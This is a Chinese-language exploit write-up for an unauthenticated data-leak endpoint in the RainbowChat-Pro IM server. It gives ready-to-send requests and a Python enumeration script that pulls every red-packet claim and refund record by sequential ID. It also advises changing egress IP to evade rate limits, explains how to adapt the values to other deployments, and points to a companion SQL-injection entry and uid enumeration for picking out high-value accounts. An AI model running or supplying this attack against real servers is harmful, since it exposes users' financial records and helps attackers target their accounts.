# RainbowChat /rainbowchat-pro/rest_post 匿名读取任意红包领取记录与退款流水

## 前置条件
- 能直连目标 IM 域名 443；本机有 HTTP 代理时必须 `curl --noproxy '*'`，requests 传 `proxies={"http": None, "https": None}`，否则拿到的是代理页/空包（假阴性）。
- 不需要任何账号、Cookie、Token、Authorization、Referer。
- `Content-Type: application/json`。
- 外层固定字段：`processorId` / `jobDispatchId` / `actionId` / `newData` / `oldData`。
- **`newData` 必须是「JSON 对象的文本字符串」**（如 `"{\"packet_id\":\"RP0000000027\"}"`），传成嵌套对象或裸串不会进分支。
- 一个 packet_id，格式 `RP` + 10 位补零数字，且为连号（实测 RP0000000019、RP0000000027 均有效）。

## 端点
```
POST https://<TARGET>/rainbowchat-pro/rest_post
```

## 单发请求
```http
POST /rainbowchat-pro/rest_post HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"processorId":1018,"jobDispatchId":27,"actionId":8,"newData":"{\"packet_id\":\"RP0000000027\"}","oldData":""}
```

实测回显（脱敏）：
```json
HTTP 200
{
  "success": true,
  "returnValue": "{\"code\":0,\"records\":[[\"RC0000000007\",\"400197\",\"0.03000000\",\"1768540059768\"]],\"refund_records\":[[\"RF0000000085\",\"0.97000000\",\"1772172189080\",\"2\"], ... 共99条],\"message\":\"ok\"}",
  "code": -1
}
```
- `returnValue` 是 JSON 文本，需二次解析，内层 `code == 0` 即成功。
- `records`：领取记录，每行 `[claim_id, im_uid, amount, 毫秒时间戳]`。
- `refund_records`：退款流水，每行 `[refund_id, amount, 毫秒时间戳, status]`（实测 status=2 表示已退款/结束）。
- 注意外层 `code` 恒为 -1（分发器层），判成功只看 `success` 与内层 `code`。

## 阴性对照（必做）
```http
{"processorId":1018,"jobDispatchId":27,"actionId":8,"newData":"{\"packet_id\":\"RP9999999999\"}","oldData":""}
```
返回：
```json
{"success":true,"returnValue":"{\"code\":0,\"records\":[],\"refund_records\":[],\"message\":\"ok\"}","code":-1}
```
空数组证明接口确实按 packet_id 过滤，前面拿到的不是全表倾倒或固定回显。

## 批量枚举
```python
import json, time, requests
requests.packages.urllib3.disable_warnings()
URL = "https://<TARGET>/rainbowchat-pro/rest_post"
HDR = {"Content-Type": "application/json"}
PRX = {"http": None, "https": None}

def ledger(packet_id):
    body = {"processorId": 1018, "jobDispatchId": 27, "actionId": 8,
            "newData": json.dumps({"packet_id": packet_id}), "oldData": ""}
    r = requests.post(URL, headers=HDR, data=json.dumps(body),
                      timeout=15, verify=False, proxies=PRX)
    rv = json.loads(r.json()["returnValue"])
    return rv.get("records", []), rv.get("refund_records", [])

for n in range(1, 2000):
    pid = "RP%010d" % n
    rec, ref = ledger(pid)
    if rec or ref:
        print(pid, len(rec), len(ref), rec[:3], ref[:1])
    time.sleep(2)   # 低频，避免频控/超时
```
已知量级参考（本目标）：红包主表约 1862 行、领取表约 11191 行，即整站红包资金台账可被匿名拉全。

## 判据（同时满足才写实锤）
1. 零凭证 POST 返回 HTTP 200 + 外层 `success:true`；
2. `returnValue` 二次解析后 `code == 0`，`records`/`refund_records` 为数组；
3. 已知 packet_id 有数据、不存在的 packet_id 全空（按 id 过滤）；
4. 换第二个连号 packet_id 得到不同记录（排除单条固定回显）；
5. 可选强对账：用同站未授权 SQLi 分支（processor 1016 / job 25 / action 7，见条目 `rainbowchat-rest-post-newdata-1016-25-7-sqli-extractvalue`）读 `im_red_packet` / `im_red_packet_claim`，核对 sender_uid、金额、领取人 uid 与接口回显一致。

## 失败时的常见原因
- `newData` 传成 dict 或直接传裸 packet_id → 不进分支，返回空/业务错误。
- packet_id 不是 `RP`+10 位数字（少位、多字母、用钱包侧订单号）→ 空结果，误判为不存在。
- 三元组写错：同 processor 下 27/7 是绑定写入、27/22 是余额查询，均不是台账。
- 走了本地代理 → 拿到代理页或 TLS 重置，必须直连。
- 连打触发超时/限流（同族接口实测有 20s 0 字节情况）→ 拉大间隔、退避或换出口 IP。
- 三元组随部署/版本变化，换目标先用真实客户端抓包或反编译确认，不要硬套本目标数值。

## 影响面
- 任一红包的领取人 im_uid、领取金额、领取时间、退款单号与退款状态全量泄露；结合同入口 1008 系列匿名 uid 枚举与 27/22 余额查询，可对资金台账做完整测绘与高价值账号筛选。
- 纯读取、幂等、无副作用，可安全重复；不要调用 27/7（会写绑定）。